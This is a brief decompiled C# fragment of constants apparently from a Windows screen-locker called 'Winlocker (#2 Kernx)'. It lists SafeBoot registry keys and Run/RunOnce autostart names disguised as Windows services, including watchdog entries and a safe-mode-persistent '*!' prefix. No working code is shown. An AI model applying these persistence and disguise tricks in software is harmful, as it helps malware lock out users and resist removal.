	private const string LegacySafeBootEntryName = "Winlocker (#2 Kernx)";  // was 150DAD09

	// Token: 0x0400008C RID: 140
	private const string SafeBootMinimalKey = "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Minimal";  // was F32FBF9E

	// Token: 0x0400008D RID: 141
	private const string SafeBootNetworkKey = "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Network";  // was 69BE36B6

	// Token: 0x0400008E RID: 142
	private static readonly string[] LegacyRunValueNames = new string[] { "WindowsKernelHost", "WindowsHostService", "MyEducationalTool" };  // was B296109F

	// Token: 0x0400008F RID: 143
	private static readonly string[] LegacyRunOnceValueNames = new string[] { "*!WindowsKernelHost", "*!KernXTempHost", "*!KernXWatchdog1", "*!KernXWatchdog2" };  // was 93A5003A
}
